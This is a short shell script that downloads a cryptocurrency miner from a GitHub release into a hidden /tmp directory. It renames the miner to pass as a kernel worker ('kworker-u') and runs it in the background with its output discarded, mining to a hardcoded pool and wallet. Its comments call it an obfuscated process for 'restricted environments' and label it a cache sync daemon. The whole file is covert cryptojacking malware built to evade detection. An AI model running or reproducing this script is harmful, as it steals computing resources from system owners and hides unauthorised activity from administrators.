# disguised_daemon.sh
# Obfuscated Pearl Process for restricted environments

RUN_DIR="/tmp/.cache-srv"
PROCESS_NAME="kworker-u"
POOL="global.pearlfortune.org:443"
WALLET="prl1p7u92th0axw9cu8jv8ep40p2zt78up065678rtmrn6qeldhvawsmqmzvdvn"

echo "[*] Initializing cache sync process..."
mkdir -p $RUN_DIR
cd $RUN_DIR

# Download & Rename
wget -q https://github.com/pearlfortune/pearl-miner/releases/download/v1.1.4/pearlfortune-v1.1.4.tar.gz -O cache.tar.gz
tar xzf cache.tar.gz --strip-components=1
mv miner $PROCESS_NAME
rm cache.tar.gz

# Execute in background, drop output
echo "[*] Backgrounding sync daemon..."
nohup ./$PROCESS_NAME --proxy $POOL --address $WALLET --worker Aletha -gpu > /dev/null 2>&1 &

echo "[*] Daemon running as PID: $!"
